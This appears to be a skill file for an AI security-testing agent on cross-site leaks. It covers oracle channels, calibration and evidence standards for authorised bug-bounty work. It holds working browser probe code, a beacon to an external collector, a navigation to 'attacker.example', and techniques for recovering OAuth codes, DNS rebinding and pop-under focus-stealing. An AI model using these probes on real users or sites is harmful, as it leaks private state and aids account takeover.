---
name: xs-leaks-client-side
category: vulnerabilities
aliases: ["xsleaks", "xs-search", "cross-site-leaks"]
description: Executable cross-site leak testing - the oracle taxonomy (error, status, redirect, ETag, length, timing, cache, frame count), calibration and reliability discipline, exact probe blocks, and the evidence bar for one reliable victim-state bit
depends_on: [browser-isolation-side-channels, cors-misconfiguration, cache-poisoning]
---

# XS-Leaks and Client-Side State Inference

An XS-Leak does not read a cross-origin response. It infers one bit about a victim's state from a
browser side channel: whether a resource loaded, how many frames a document contains, whether a
redirect happened, whether a cache entry exists, how long a load took, or what a validator did on
revalidation. The attacker's capability is narrower than a blind server oracle: it cannot send the
victim's request, cannot set request headers, cannot read the response, and cannot choose the
victim's credentials. It can only make the victim's browser fetch a URL, or fetch a URL itself and
measure what the browser did.

That makes this a proof discipline, not a payload list. A timing difference is not a finding until
it classifies one future measurement without guessing, separates two states you control, and has a
negative control. The unit of proof is **one bit you can read at will**.

## Ownership Boundaries

| Question | Owner |
| --- | --- |
| Isolation mechanics: COOP, COEP, CORP, cache partitioning, site isolation, PNA | `browser-isolation-side-channels` |
| The oracle taxonomy, probe blocks, calibration, evidence bar for this class | this file |
| Generic blind-oracle calibration ladder and extraction loops | `blind-oracle-harness` |
| postMessage handlers, wildcard targetOrigin, opener token theft | `postmessage-security` |
| JSONP and script-inclusion reads | `jsonp-cross-origin-leak` |
| Direct cross-origin read through a CORS misconfiguration | `cors-misconfiguration` |
| Shared-cache poisoning and cache deception | `cache-poisoning`, `web-cache-deception` |
| Cross-site WebSocket read and socket Origin checks | `websocket-security` |
| Embedding and UI redressing as its own finding | `clickjacking` |
| Enumeration payoff and reporting | `user-enumeration`, `broken-authentication` |
| A/B control discipline for access-control predicates | `authorization-semantics-review` |

## When to Use

- The target has authenticated state that changes a browser-observable behavior: login state,
  role, account existence, search results, cart or workflow step.
- A state-dependent response is frameable, cacheable, redirecting, error-returning, or slow.
- The app sets COOP, COEP, CORP, `frame-ancestors` or `SameSite` inconsistently across routes.
- A resource is fetchable cross-origin with the victim's cookies (`SameSite=None`).
- You can host a probe page on an origin in scope and drive two accounts you own.

Not for: reading another origin's body (that is CORS, JSONP or a postMessage handler bug), a
server-side blind oracle you can query directly (`blind-oracle-harness`), or proving a browser
vulnerability with no target-specific observation.

## Mechanism Table

The mechanism is a target behavior that differs between victim states and survives to a browser
observable. Pick the mechanism the target actually exhibits before picking a channel.

| Target mechanism | Survives as | Channel | Determinism |
| --- | --- | --- | --- |
| One state returns an error, the other a valid resource | Load or error event on a subresource | Error | Deterministic |
| One state redirects (login, canonical, locale, 404 bounce) | Redirect filtered response or extra RTT | Status, redirect | Deterministic |
| One state stores a validator, the other does not | Browser-managed revalidation outcome | ETag | Calibrated |
| One state returns a larger body | Transfer duration on a throttled link | Length | Calibrated, weak |
| One state renders more or fewer frames or widgets | `window.length` of the embedded document | Frame count | Deterministic |
| One state renders slower (data, queries, images) | Load event duration | Timing | Calibrated |
| One state writes a cacheable entry, the other misses | Cache hit versus network fetch | Cache | Calibrated |
| One state sets isolation headers that sever the handle | Window reference, frame count, timing | Several | Deterministic |

## Oracle Taxonomy

Eight channels, ordered by reliability. Climb only when the channel above is blocked, and measure
the blocker rather than assuming it.

| # | Channel | Browser primitive | What it leaks | Blocked by |
| --- | --- | --- | --- | --- |
| 1 | Error | `img` or `script` `onload` versus `onerror` | Resource existence, status family, authorization state | CORP, `nosniff` with a type mismatch, ORB on fetch |
| 2 | Status | Resource load outcome; `fetch` rejection only on network failure | Whether a URL answers successfully at all | Same as error; `fetch` no-cors hides HTTP status |
| 3 | Redirect | `fetch(..., {redirect: "manual"})` gives `opaqueredirect`; navigation RTT count | Whether the state produced a redirect, not its target | Redirect mode restrictions, service worker interception |
| 4 | Frame count | `iframe.contentWindow.length` is readable cross-origin | Document structure, list length, login widget presence, A/B variant | `X-Frame-Options`, CSP `frame-ancestors`, COEP on the embedding page |
| 5 | Cache | Load duration after the victim warmed the entry; `Age`, `X-Cache` from traffic | Whether a state-dependent resource was stored | Cache partitioning by top-level site, `no-store`, `Vary` on credentials |
| 6 | ETag | Browser sends `If-None-Match` on `cache: "no-cache"`; 304 is fast, 200 is slow | Whether the state changed the validator | `no-store`, memory cache, partitioning, volatile ETags |
| 7 | Timing | Load duration of an image, iframe or fetch, sampled | Response time difference, size difference | Jitter, connection reuse, timer coarsening, throttling |
| 8 | Length | Transfer duration scaled by a known bandwidth; not a byte count | Body size class, not exact bytes | Compression, chunking, HTTP/2, bandwidth variance |

Two facts govern the taxonomy. First, `fetch` with `mode: "no-cors"` resolves for HTTP errors, so
it is not an error oracle; `<img>` and `<script>` are. Second, cookies decide whether the oracle
sees the victim's state at all: a cross-site subresource request carries `SameSite=None` cookies
only, so a `Lax` session cookie makes every authenticated subresource oracle anonymous. Top-level
navigation carries `Lax` cookies, which is why navigation-based channels survive where subresource
channels do not.

## Exact Requests and Probes

Every probe is one HTML page. The agent has no page-side eval, so the page must report its own
result: write it into the DOM for `browser_session` screenshot or checkpoint, and beacon it to a
collector (`oob_create` URL) whose hits are read with `oob_hits`.

Harness skeleton:

```html
<!doctype html>
<html><body>
<pre id="r">running</pre>
<script>
const TARGET = "https://target.example";
const COLLECT = "https://<collector-host>/px";
const TAG = "B";   // which victim state this run represents: A or B

function report(obj) {
  document.getElementById("r").textContent = JSON.stringify(obj);
  navigator.sendBeacon(COLLECT + "?tag=" + encodeURIComponent(TAG) +
    "&data=" + encodeURIComponent(JSON.stringify(obj)));
}
function bust(url) {
  return url + (url.includes("?") ? "&" : "?") + "cb=" + Math.random().toString(36).slice(2);
}
</script>
</body></html>
```

The cache-buster is a probe tool, not a default: verify the app answers identically with an unknown
parameter before trusting it, and omit it when the channel is about a clean URL.

Exact request form per channel, all cross-origin from the probe page:

| Channel | Exact request form | What the browser hands back |
| --- | --- | --- |
| Error | `<img src="URL">` with `onload` and `onerror` | event class: load or error |
| Status | `<script src="URL">`, `nosniff` separates type classes | event class, not the status code |
| Redirect | `fetch(URL, {mode: "no-cors", redirect: "manual", credentials: "include"})` | `response.type`: `opaqueredirect` or `opaque` |
| Frame count | `<iframe src="URL">` then `iframe.contentWindow.length` | integer |
| Cache | `fetch(URL, {mode: "no-cors", credentials: "include"})` twice, plus a cache-busted baseline | load durations |
| ETag | same fetch with `cache: "no-cache"` against `cache: "no-store"` | revalidation and full-body durations |
| Timing | `new Image().src = URL`, repeated and interleaved | load duration per sample |
| Length | same as timing with `cache: "no-store"` forced | duration, converted to a size class |

### P1 - Frame count (deterministic)

```js
function frameCount(url) {
  return new Promise((resolve) => {
    const f = document.createElement("iframe");
    f.onload = () => {
      let n = -1;
      try { n = f.contentWindow.length; } catch (e) { n = -2; }
      f.remove();
      resolve(n);
    };
    f.src = url;
    document.body.appendChild(f);
  });
}
// Three loads per state. A stable integer that differs by at least 1 between A and B is the oracle.
```

A frame blocked by `X-Frame-Options` or `frame-ancestors` also reports 0. Embed a known-frameable
control page from the same origin first; if it also reports 0, the channel is blocked and the
number means nothing.

### P2 - Error and load oracle (deterministic, one bit)

```js
function loadOracle(url) {
  return new Promise((resolve) => {
    const img = new Image();
    img.onload = () => resolve("load");
    img.onerror = () => resolve("error");
    img.src = bust(url);
  });
}
// Three loads per state. "load" for one state and "error" for the other is the oracle.
// Same class for both states means the resource does not depend on the state, or CORP blocks it.
```

A `script` variant separates status classes further (`Content-Type` mismatch plus `nosniff` turns a
200 into an error), but do not stack two axes in one probe.

### P3 - Redirect and status oracle (deterministic)

```js
async function redirectOracle(url) {
  const r = await fetch(url, { mode: "no-cors", redirect: "manual", credentials: "include" });
  return r.type;   // "opaqueredirect" when the server answered a redirect, "opaque" otherwise
}
// "opaqueredirect" in one state and "opaque" in the other is the oracle. The target is not revealed.
```

### P4 - Timing oracle (calibrated)

```js
async function timingSamples(url, n) {
  const xs = [];
  for (let i = 0; i < n; i++) {
    const t0 = performance.now();
    await new Promise((resolve) => {
      const img = new Image();
      img.onload = img.onerror = resolve;
      img.src = bust(url);
    });
    xs.push(performance.now() - t0);
  }
  xs.sort((a, b) => a - b);
  const q = (p) => xs[Math.min(xs.length - 1, Math.floor(xs.length * p))];
  return { n: xs.length, p50: q(0.5), p95: q(0.95), min: xs[0], max: xs[xs.length - 1] };
}
// 30 per state, same connection warmth, same page. Decision rule below.
```

### P5 - Cache oracle (calibrated, partition-dependent)

```js
async function timeNoCors(url, opts) {
  const t0 = performance.now();
  await fetch(url, { mode: "no-cors", credentials: "include", cache: "default",
                     redirect: "follow", ...opts }).catch(() => {});
  return performance.now() - t0;
}
async function cacheOracle(url) {
  const warm = await timeNoCors(url);                                   // victim-state load
  const hit  = await timeNoCors(url);                                   // same page, should be fast
  const miss = await timeNoCors(bust(url));                             // baseline, always network
  return { warm, hit, miss, delta: miss - hit };
}
```

Partition check first: run the same pair between two origins you control, once same-site and once
cross-site. If the cross-site pair shows no `miss - hit` delta but the same-site pair does, the
cache is partitioned and only a same-site attacker origin can use this channel. A hit that your own
earlier request created is not a leak: the entry must be created by the victim state, and a second
client must read it for the shared-cache form.

### P6 - ETag and validator oracle (calibrated)

```js
async function validatorOracle(url) {
  const prime = await timeNoCors(url);                                    // stores the validator
  const reval = await timeNoCors(url, { cache: "no-cache" });             // forces If-None-Match
  const full  = await timeNoCors(bust(url), { cache: "no-store" });       // full body baseline
  return { prime, reval, full, saved: full - reval };
}
// A validator that changed with state makes revalidation return the full body: saved stays near 0.
// A validator that matches returns 304: saved is large.
```

The header itself is never readable cross-origin; only the revalidation outcome is. If
`Cache-Control: no-store` is set, no validator is stored and the channel is dead.

### P7 - Length oracle (calibrated, weak)

Length is not readable cross-origin and must not be claimed as bytes. The only form is transfer
duration on a bandwidth-limited, stable link, with the same URL shape in both states:

```js
// reuse timingSamples with cache: "no-store" forced per attempt so the full body transfers
// report the delta as a time, and convert to a size class only with a measured baseline rate
```

If the timing row cannot classify the delta single-shot, the length row cannot either. Prefer P1 to
P7 and stop at the first deterministic channel.

### P8 - Window handle and navigation oracle (deterministic, gesture-bound)

```js
const w = window.open(TARGET + "/flow", "probe", "width=420,height=420");
// After the window settles, these two are readable cross-origin:
const closed = w.closed;    // true when the flow closed the window, or when COOP severed it
const frames = w.length;    // frame count of the landing document
// window.name is readable only after navigating the window back to your own origin:
w.location = "https://attacker.example/landing";
// landing document reads window.name, which the target may have set
```

`Cross-Origin-Opener-Policy` on the target makes `closed` true and `length` 0 for a window that is
still open, which is the most common false positive in this channel. Check COOP before reading the
handle. `window.open` without a user gesture is blocked in Chrome, and this harness has no click
action, so the popup channel needs the operator's gesture and is otherwise recorded as not tested.

## Support Modules: Re-verifying, Reviving, and Recovering Oracles

The P1–P8 catalogue above is the channel ladder. The modules below are not new channels: they keep a
channel alive across browser versions, manufacture the boolean a channel reads, revive a primitive a
redirect or fetch-destination check destroyed, or recover a URL a null-origin page hid. SameSite,
partitioning, opaque handling, or LNA usually demote you to the next rung, not defeat — record the
reachable rung reached. Every primitive here is version-pinned: log browser and version per primitive
and re-verify per engagement; never ship frozen constants (throttle counts, URL caps, partitioning
scope, LNA coverage) as current facts. Interaction and local-network modules run on owned rigs only,
authorised or descoped at Gate Zero (written scope plus owned accounts/rigs; record the browser matrix
of browser, version, and profile per run, and record each item below with `record_fact`).

### S1 - Per-version channel re-verification (mandatory, before target work)

Before trusting any rung on a target, re-verify it in the current browsers on lab/reference examples
you control: test script load/error, history presence, `:visited`, `navigation.entries()`, throttle
behaviour, and sandbox behaviour, and log works/blocked per browser version. A primitive that fails
re-verification is retired for this engagement — one working origin or profile proves nothing about
another. History presence needs care: 404-class outcomes may be absent from history, so probe from a
tab you opened, then measure. `:visited` rendering cost (heavy glyphs, narrow widths) only works
within opener partitioning scope. Repeat discrimination per channel (the calibration table below
applies unchanged) before any target measurement; a hearsay primitive with no pinned-version repeated
discrimination is a hypothesis, never a finding.

### S2 - Pagination-filler boundary manufacture

When the boolean is a search or list edge rather than a page difference, manufacture the boundary:
control the input, name the two outcomes, then submit filler records until the paginated result set
overflows to its last page or edge, so the victim-state difference becomes a stable, readable
page/shape difference the frame-count or load channels can classify. Record the filler construction
(count, parameters, accounts) in the evidence pack alongside the calibration samples; a boundary
only your own probe created, with no victim-state counterpart, is not a leak.

### S3 - Impossible-behaviour loop (single-header diff → browser check → service-worker revive)

When a probe behaves impossibly (works privately, fails on the target; works extension-free, flaky
with extensions):

1. **Reproduce private/extension-free** first. Flake blamed on "the user's extensions" without this
   step is recorded as unmeasured, not as an explanation.
2. **Wire-diff** the working and failing requests to the single differing header (`traffic_search`,
   `traffic_get`); name that header in the fact record.
3. **Read the current browser check** that header feeds (destination, CORP/ORB handling, nosniff type
   class) in the pinned browser version — the check, not folklore, decides the next step.
4. **Empty-destination service-worker revive:** if a non-empty fetch destination forces a network
   error that kills `onload`, a pass-through service worker on your own probe origin can make the
   destination empty so synthetic success revives `onload`. Lab-verify the revive on your own origin
   first (S1), then apply it to the probe page; record the worker source in the evidence pack. The
   worker changes only the measurement instrument, never the target's response.

### S4 - Redirect-stop ladder (when a redirect destroys the primitive)

Walk the rungs in order and record which rung held; a step failure demotes to the next rung, it does
not end the engagement:

1. **Dangling-markup refusal:** an unescaped `<` or whitespace-class character in a URL you control
   can make the browser refuse the navigation outright, freezing the page on your probe.
2. **URL-length refusal:** an oversized URL (fragment included — never ignore the fragment in length
   reasoning) will not navigate; caps differ per stack, so fingerprint the cap in-lab per S1.
3. **Throttle burn-then-spend:** exhaust the navigation-throttle budget with disposable navigations,
   reserving just enough budget for the one navigation the primitive needs.
4. **Inherited forms-blocked sandbox:** an `iframe`/popup inside a sandboxed document without
   `allow-forms` freezes autosubmit, stopping the redirect chain at the probe.

### S5 - Null-origin URL recovery via `navigation.entries()`

A body-less error page is likely served from a null (opaque) origin: `location.href` is unreadable
and the leaked value (an OAuth code in the redirect URL is the canonical case) hides behind it.
Bounce the navigation to `about:blank`, then read the prior navigation entries with
`navigation.entries()` to recover the URLs, including OAuth codes, that the null-origin page carried.
Body-bearing errors are read directly and need no recovery. Record the entries capture verbatim;
an unrecovered URL is recorded as not tested, never reconstructed by guesswork. Verify `entries()`
availability per pinned browser version under S1 before relying on this module.

### S6 - Local rebinding/LNA and pop-under focus-steal (owned rigs only)

Owned-rig interaction modules, lab-only unless explicitly authorised and scoped; neither is
exercised against a third party's devices:

- **Local rebinding/LNA:** run the rebinding loop — DNS flip from public to localhost/LAN plus cache
  expiry — against your own rig; if LNA blocks the public-to-local fetch, test the retained-window
  navigation variant instead. Assess the local service's Host-header validation before claiming the
  local target is reachable at all. This is the client-side sibling only; server-side SSRF/file-read
  keeps its own lane.
- **Pop-under:** open a same-origin window, steal focus (for example via a notification flow), clean
  up deterministically on `onblur` (no blind timers), then move/resize/shrink the window while it is
  still same-origin, navigate it to the sensitive flow, and scroll with `#fragment` to centre the
  target. The pop-under position is the primitive; prove it on the owned rig per S1 before any
  target-adjacent use.

### S7 - Sanitiser-split watchlist (`<selectedcontent>` clone-race, declarative-partial)

Hypothesis-labelled watch items, tested on owned setups only and never reported as findings until
repeated lab discrimination succeeds pinned (S1): `<selectedcontent>` clone-race probes, and
SVG/Math declarative-partial CSS behaviour. Guest-flagged or unshipped features (declarative-partial
CSS bypass, `<template src>` with sanitisation disabled) stay lab hypotheses. A confirmed split
leaves this file: file it to the XSS/DOM owners (`postmessage-security` for handler reads; the class
skills own payload depth) with the sanitiser-split evidence attached, and record the hypothesis
ledger (lab-confirmed vs guest-flagged/unshipped) in the output either way.

## Calibration and Reliability Discipline

Calibration answers one question: can one future measurement be classified without guessing? It is
the same discipline as `blind-oracle-harness`, with browser noise added.

| Channel | Samples per state | Decision rule | Reject when |
| --- | --- | --- | --- |
| Error and status | 3 | class is stable per state and opposite between states | one state produces both classes |
| Redirect | 3 | `opaqueredirect` stable per state, opposite between states | both states redirect, or neither does |
| Frame count | 3 | stable integer, differs by at least 1 | either state varies, or the control frame is also 0 |
| Cache | 1 warm, 2 reads, second client | victim-created entry read back after the state load; miss minus hit is large | hit precedes the victim load, or your own request created it |
| ETag | 1 prime, 3 revalidations | saved time present in one state, absent in the other | `no-store`, or revalidation time is constant |
| Timing | 30 | p50 gap above max(3x spread, 10 ms), false twin at baseline | distributions overlap |
| Length | 30 | same rule as timing, reported as a time | delta is inside the baseline range |

Six steps, in order:

1. **State pair.** Two accounts you own, same product role where possible, same browser build,
   same network, fresh profile per state. Record the browser version and the headers below.
2. **Isolation audit.** For each candidate URL, read the response headers from captured traffic:
   `Cross-Origin-Opener-Policy`, `Cross-Origin-Embedder-Policy`, `Cross-Origin-Resource-Policy`,
   `X-Frame-Options`, `Content-Security-Policy: frame-ancestors`, `Cache-Control`, `ETag`,
   `Vary`, `Set-Cookie` (SameSite, Secure, Partitioned), `Timing-Allow-Origin`,
   `Permissions-Policy`. A blocker here is a negative result, not a bypass.
3. **Deterministic first.** Test channels 1 to 4 before any timing work. A stable integer or event
   class that differs needs no statistics.
4. **Stochastic protocol.** For timing and length, warm the connection with three discarded loads,
   then 30 samples per state, interleaved (A, B, A, B) so drift hits both. Report p50, p95, spread.
5. **Prediction.** Write the expected second measurement before taking it; a prediction that lands
   is evidence, a post-hoc match is curve fitting.
6. **Replication.** A verdict must hold in a second window or a second browser session. Disagreement
   is a finding about the environment, not an invitation to pick the friendlier block.

Noise sources and their controls:

| Noise | Effect | Control |
| --- | --- | --- |
| Cold DNS and TLS on the first request | inflates the first sample | three discarded warmups |
| Connection reuse and HTTP/2 multiplexing | compresses later samples | same page, same connection shape, interleave states |
| Browser cache and memory cache | near-zero later samples | `cache: "no-store"` for timing rows, cache-buster per attempt |
| Service worker and prefetch | serves or starts a request you did not make | fresh profile, check `navigator.serviceWorker` |
| Timer coarsening | floors the resolution (about 0.1 ms to 1 ms) | effect must exceed the floor; prefer deterministic channels |
| Background tab throttling | clamps timers and load events | keep the probe tab foregrounded |
| CDN, VPN, proxy, power saving | shifts the whole window | same window, interleaved, replicate |
| A/B tests and personalization | changes the document structure per session | same account, repeated loads |
| Bot defence | serves a challenge page in one state | detect the challenge in traffic, discard the sample |

Reliability tiers, recorded with every result: `D` deterministic (event class or integer), `S`
stochastic but single-shot classifiable after calibration, `X` degenerate (the false case and the
not-triggered case are indistinguishable). An `X` channel is not a finding; amplify it, move to
another channel, or record it as a negative.

## Decision Tree

```
can you produce two victim states you control?
  no -> stop: nothing to calibrate
  yes
   |
   +-- does a target response differ between the states? (traffic_search, traffic_get)
   |      no -> stop: the app does not expose state here
   |      yes
   |
   +-- audit isolation headers on that URL
   |      frame-ancestors / XFO ok? ....... yes -> P1 frame count, iframe timing
   |      COOP absent? .................... yes -> P8 window handle
   |      CORP ok and SameSite=None? ...... yes -> P2 load/error, P3 redirect, P4 timing
   |      cacheable with a shared or same-site cache? -> P5 cache, P6 ETag
   |      nothing survives ................ -> record the blocker, move to another route
   |
   +-- is the surviving channel deterministic (1, 2, 3, 4, 8)?
   |      yes -> 3 samples per state, class must be stable and opposite
   |      no  -> calibrate per the table, 30 samples, prediction, replicate
   |
   +-- does the bit matter? (login state, role, account existence, query match, workflow step)
          no -> stop: a reliable bit about public state is not a finding
          yes -> quantify the bit and its consequence, then evidence
```

## Validation

- Two states are defined and controlled by you; the state difference is named (one field, one
  response, one decision), not a whole page.
- The probe is one page, one URL, one variable, and the attacker origin is distinct from the target
  origin unless the attack model explicitly relies on same-site.
- Deterministic channel: three identical observations per state, and the control page proves the
  channel is not blocked for both states.
- Stochastic channel: 30 samples per state, interleaved, p50 gap above max(3x spread, 10 ms), false
  twin at baseline, and one replication in a second window.
- The prediction was written before the confirming measurement.
- The isolation headers for the tested URL are recorded, and each blocker is stated as a blocker.
- The delivery path is real: a page the victim state would visit can carry the probe, and the state
  persists long enough to be measured. Prove it with your own victim-state account.
- The measurement is not self-inflicted: the attacker's own earlier request did not warm the cache,
  and the load did not come from a prefetch or a service worker.
- The bit is quantified: binary or N-ary, how many requests per bit, and what it enables.
- Cleanup: no persistence, no payload beyond the measurement, no data read past the bit.

## False Positives

- The difference disappears in a fresh profile, a second browser or a different network: you
  measured warm state, not victim state.
- Both states move together: the channel measures the environment or a load balancer.
- The frame count is 0 for both states because `X-Frame-Options` or `frame-ancestors` blocked the
  embed; the oracle never ran.
- COOP makes an open window report `closed` and `length` 0; the handle channel looks dead when it
  is only severed.
- `fetch` no-cors resolves for 404 and 500, so "fetch succeeded" is read as state success.
- The cache "hit" was created by your own earlier request, or by a prefetch, not by the victim.
- Cache partitioning silently kills the cross-site form; the same-site form still works.
- `SameSite=Lax` or `Strict` withholds the session cookie from cross-site subresources, so the
  "authenticated" oracle is actually anonymous.
- The timing delta is below the timer floor or inside the baseline spread; one sample is not proof.
- The leaked bit is already public: a public profile page, a login page that always renders, a
  search result count shown unauthenticated.
- The probe only distinguishes your own logged-in browser from your own logged-out browser, with no
  path that makes a victim visit the page.
- The difference is a WAF or bot challenge page, not application state.

## Chain

| Base oracle | Chain with | Impact | Second owner |
| --- | --- | --- | --- |
| Login-state bit | Targeted phishing or account enumeration | Account takeover setup at scale | `broken-authentication`, `user-enumeration` |
| Account-existence bit | Registration or reset abuse | User enumeration, credential stuffing target list | `user-enumeration` |
| Search-query match bit | Search history or private-content inference | Privacy breach, targeted extortion | `information-disclosure` |
| Frame-count or cache bit on a private resource | Product knowledge correlation | Existence of private programs, reports, records | `asset-value-and-duplicate-risk` |
| Cache probe on a shared cache | Cache deception or poisoning | Another user's response served to you | `cache-poisoning`, `web-cache-deception` |
| Redirect oracle on an OAuth or SSO flow | Flow-state inference | Linking or session state disclosure | `oauth-oidc-attacks` |
| ETag or length oracle on a redacted field | Character-by-character reconstruction | Full value recovery from one bit per request | `blind-oracle-harness` |
| Window-handle timing | UI redressing window | One-click action in the victim state | `clickjacking` |

## Evidence Bar

A valid report carries all of: the probe page source and the origin it is served from; the two
victim states with the accounts and the exact request that differs; the channel and why it was
chosen; the calibration table (samples, median and spread, threshold, `D` or `S` tier); the negative
control transcript and the blocked-channel results; the pre-registered prediction and the
confirming measurement; the isolation headers of the tested URL; the delivery path (how a victim in
the state reaches the page); the bit and its consequence; and the honest boundary (what the oracle
cannot distinguish, what was not tested, and which browsers or versions it was verified on).

Not proof: a single timing sample, a difference that disappears on a fresh profile, a frame count
without a frameable control, an unblocked embed of a page that is identical in both states, a cache
hit you created yourself, a theoretical browser behavior with no target observation, or an inferred
bit with no stated consequence.

## Platform Execution Path

- `browser_session` opens the probe page and the target; actions `open`, `navigate`, `audit_identity`,
  `checkpoint`, `screenshot`, `har`, `pause`, `resume`, `close`, `status`. There is no page-side
  eval, so the page must render its result into the DOM (captured by `screenshot` or `checkpoint`)
  and beacon the machine-readable result to the collector. `audit_identity` confirms which
  principal the session is in, which is how state A and state B are proven distinct.
- `oob_create` mints the collector URL embedded in the page; `oob_hits` confirms the measurement
  arrived, with the tag and the JSON payload. A hit that never arrives is a failed run, not a
  negative oracle.
- `traffic_search` with `host` and `body_contains` finds the state-dependent URL and the probe
  requests; `traffic_get` and `traffic_blob` return the headers that decide the channel (COOP, CORP,
  XFO, `frame-ancestors`, `Cache-Control`, `ETag`, `Vary`, `Set-Cookie`).
- `js_pipeline` (source `traffic` or source `run`) locates the state-dependent URL, parameter and
  client-side branch in bundles before probing; `recon_run` supplies archived state pages and
  retired routes that still differ by state.
- `obsidra_test_account` supplies state A and state B: `plan`, `register`, `import`, `list`, `get`,
  `verify`, `confirm`, `delete`, `email_check`, `lease`, `renew_lease`, `release_lease`,
  `lease_status`. Prefer program-provided accounts; never build a state from a real user.
- `program_intel` for scope, whether the program accepts side-channel classes, and the delivery
  rules; `honeypot_check` before trusting a suspiciously clean cache hit or an odd frame count.
- `record_fact` for the calibration table, the header audit and the branch verdict, with
  `confidence` observed or inferred and `asset_ids` for the target URL; `hunt_memory` before
  repeating a dead channel.
- `chain-building` for the chain shape; `bind_finding_traffic` with the false-state run as
  `baseline` and the true-state run as `proof`; `report_finding`; `update_finding_report` for the
  browser and channel coverage.

## Stop Rules

- A channel that classifies a single future measurement is calibrated; stop sampling and use it.
- A blocker measured is a negative result: record it and move to the next channel, do not invent a
  bypass.
- One bit, one finding. State A versus state B, and the consequence, belong in one report; variant
  URLs and channels belong in the same report as a coverage matrix.
- Never lure a real user. The two states are yours; the victim path is described, not exercised on
  a third party.
- If the only surviving channel needs a gesture or an origin you cannot host in scope, record the
  attempt as a fact at confidence inferred and stop.
- One request per bit is acceptable when the bit is high value; hundreds of requests per bit need a
  budget check against the rate limit first.

## Corpus Basis

- `vendor-005` - the 2025 review's explicit conclusion is that side channels became a core
  exploitation primitive; channel-first design enumerates every observable (status, length, ETag,
  timing, error text, cache state) before a blind case is called unexploitable, and one bit per
  request is still a finding when the secret is high value -
  https://portswigger.net/research/top-10-web-hacking-techniques-of-2025
- `vendor-003` - remote timing is practical once jitter is removed and the effect is amplified;
  compare the bottom quartile of two sets of 30, amplify rather than add samples, and prefer a
  measurement order that survives noise -
  https://portswigger.net/research/listen-to-the-whispers-web-timing-attacks-that-actually-work
- `vendor-001` - cache rules and the origin parse the URL differently; the non-cacheable baseline
  comes first, then the hit or miss comparison, and exploitation is confirmed by reading a uniquely
  identifiable response from a second client -
  https://portswigger.net/research/gotta-cache-em-all
- `vendor-009` - a path-prefix cache rule plus lax normalisation stored an authenticated response
  under an attacker-chosen URL; the proof required a cachebuster that the CDN ignores and a read
  from a second, unauthenticated client -
  https://nokline.github.io/bugbounty/2024/02/04/ChatGPT-ATO.html
- `vendor-007` - a window-based technique needs no framing, so `X-Frame-Options` and
  `frame-ancestors` say nothing about whether the window channel is open -
  https://www.paulosyibelo.com/2024/12/doubleclickjacking-what.html
- `vendor-024` - WebSocket handshakes are outside the same-origin policy; cross-site reads depend on
  Origin validation inside the protocol, and browser behaviour differs materially across engines -
  https://blog.includesecurity.com/2025/04/cross-site-websocket-hijacking-exploitation-in-2025/
- `given-007` - a timing claim becomes proof by proportionality: the same request with a doubled
  payload must double the measured latency, and the second measurement is predicted before it is
  taken - https://www.synack.com/exploits-explained/blind-rce-dns-exfil-door-control-system/
- `given-008` - a conditional oracle exists so the false case and the not-triggered case stay
  distinguishable; when they are indistinguishable the oracle is degenerate and must be fixed
  before any conclusion is drawn -
  https://www.synack.com/exploits-explained/blind-rce-dns-exfil-door-control-system/

## See Also

- `browser-isolation-side-channels` for COOP, COEP, CORP, cache partitioning and PNA mechanics.
- `blind-oracle-harness` for the generic calibration ladder and extraction loops.
- `postmessage-security` and `jsonp-cross-origin-leak` when the leak becomes a direct read.
